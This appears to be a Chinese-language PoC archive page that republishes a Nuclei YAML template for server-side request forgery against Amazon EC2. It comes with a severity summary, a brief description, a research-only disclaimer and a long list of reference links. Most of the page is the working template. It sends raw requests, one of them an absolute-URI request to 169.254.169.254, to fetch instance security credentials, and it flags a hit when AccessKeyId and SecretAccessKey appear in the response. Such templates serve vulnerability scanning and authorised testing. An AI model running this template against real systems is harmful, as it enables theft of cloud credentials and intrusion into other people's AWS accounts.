---
title: 'amazon-ec2-ssrf: Amazon EC2 - Server-side request forgery (SSRF)'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Amazon EC2
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/amazon/amazon-ec2-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/i5AO3T8Br4se9PJmd8Yr59sHCYctaLjkRMU0Mc0tzZuRc58rBPwhs02z7hiTQQddXE7gyeT0iM5NYEnIC-uhE3LbABAZL9B-27EDkisNvQWUOWkbIQ
references:
- https://www.f5.com/labs/articles/campaign-targets-amazon-ec2-instance-metadata-via-ssrf
- https://hackingthe.cloud/aws/exploitation/ec2-metadata-ssrf/
- https://www.resecurity.com/blog/article/ssrf-to-aws-metadata-exposure-how-attackers-steal-cloud-credentials
- https://medium.com/@p.ra.dee.p_0xx01/unauthenticated-ssrf-to-aws-ec2-credentials-01884dcc830e
- https://onsecurity.io/article/pentest-files-ec2-creds-via-server-side-request-forgery-2/
- https://github.com/baptisteArno/typebot.io/security/advisories/GHSA-8gq9-rw7v-3jpr
- https://www.fortinet.com/resources/articles/aws-credential-compromises-tied-to-grafana-ssrf-attacks
- https://docs.aws.amazon.com/codeguru/detector-library/go/server-side-request-forgery/
- https://sourcery.ai/vulnerabilities/ckv-aws-79
- https://www.giac.org/paper/gcia/13843/catch-can-detecting-server-side-request-forgery-attacks-amazon-web-services/175216
- https://www.appsecure.security/blog/ssrf-cloud-environments
- https://securitylabs.datadoghq.com/articles/misconfiguration-spotlight-imds/
- https://blog.christophetd.fr/abusing-aws-metadata-service-using-ssrf-vulnerabilities/
- https://www.rkon.com/articles/exploit-ssrf-to-gain-aws-credentials/
- https://signmycode.com/blog/amazon-ec2-instance-metadata-targeted-via-server-side-request-forgery-ssrf
- https://s4e.io/tools/amazon-ec2-ssrf-scanner
---

# amazon-ec2-ssrf: Amazon EC2 - Server-side request forgery (SSRF)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/i5AO3T8Br4se9PJmd8Yr59sHCYctaLjkRMU0Mc0tzZuRc58rBPwhs02z7hiTQQddXE7gyeT0iM5NYEnIC-uhE3LbABAZL9B-27EDkisNvQWUOWkbIQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Amazon EC2
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SSRF vulnerability exists in Amazon EC2, or Amazon Elastic Compute Cloud which is a web service provided by Amazon Web Services (AWS) that offers resizable compute capacity in the cloud.

## PoC

```yaml
id: amazon-ec2-ssrf

info:
  name: Amazon EC2 - Server-side request forgery (SSRF)
  author: DhiyaneshDk
  severity: critical
  description: SSRF vulnerability exists in Amazon EC2, or Amazon Elastic Compute Cloud which is a web service provided by Amazon Web Services (AWS) that offers resizable compute capacity in the cloud.
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N
    cvss-score: 9.3
    cwe-id: CWE-441,CWE-918
  metadata:
    verified: true
    max-request: 2
    shodan-query: "Server: EC2ws"
  tags: aws,ec2,ssrf,amazon,vuln

http:
  - raw:
      - |+
        GET {{BaseURL}}/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance HTTP/1.1
        Host: {{Hostname}}

      - |+
        @tls-sni: {{Hostname}}
        GET http://169.254.169.254/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance HTTP/1.1
        Host: {{Hostname}}

    stop-at-first-match: true
    unsafe: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "AccessKeyId"
          - "SecretAccessKey"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402201cf00b3ba05bd8ab8727f3f7e8dee7d71fdc03de9f08910b994cd40f44b13730022022f42e96dd01f58ec85314d222c5ab3049c06adb371d0316fefcb54453e87494:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_amazon-ec2-ssrf-amazon-ec2-server-side-request-forgery-ssrf.yaml`](../../pocs/2025/2025_amazon-ec2-ssrf-amazon-ec2-server-side-request-forgery-ssrf.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/amazon/amazon-ec2-ssrf.yaml
- https://www.f5.com/labs/articles/campaign-targets-amazon-ec2-instance-metadata-via-ssrf
- https://hackingthe.cloud/aws/exploitation/ec2-metadata-ssrf/
- https://www.resecurity.com/blog/article/ssrf-to-aws-metadata-exposure-how-attackers-steal-cloud-credentials
- https://medium.com/@p.ra.dee.p_0xx01/unauthenticated-ssrf-to-aws-ec2-credentials-01884dcc830e
- https://onsecurity.io/article/pentest-files-ec2-creds-via-server-side-request-forgery-2/
- https://github.com/baptisteArno/typebot.io/security/advisories/GHSA-8gq9-rw7v-3jpr
- https://www.fortinet.com/resources/articles/aws-credential-compromises-tied-to-grafana-ssrf-attacks
- https://docs.aws.amazon.com/codeguru/detector-library/go/server-side-request-forgery/
- https://sourcery.ai/vulnerabilities/ckv-aws-79
- https://www.giac.org/paper/gcia/13843/catch-can-detecting-server-side-request-forgery-attacks-amazon-web-services/175216
- https://www.appsecure.security/blog/ssrf-cloud-environments
- https://securitylabs.datadoghq.com/articles/misconfiguration-spotlight-imds/
- https://blog.christophetd.fr/abusing-aws-metadata-service-using-ssrf-vulnerabilities/
- https://www.rkon.com/articles/exploit-ssrf-to-gain-aws-credentials/
- https://signmycode.com/blog/amazon-ec2-instance-metadata-targeted-via-server-side-request-forgery-ssrf
- https://s4e.io/tools/amazon-ec2-ssrf-scanner
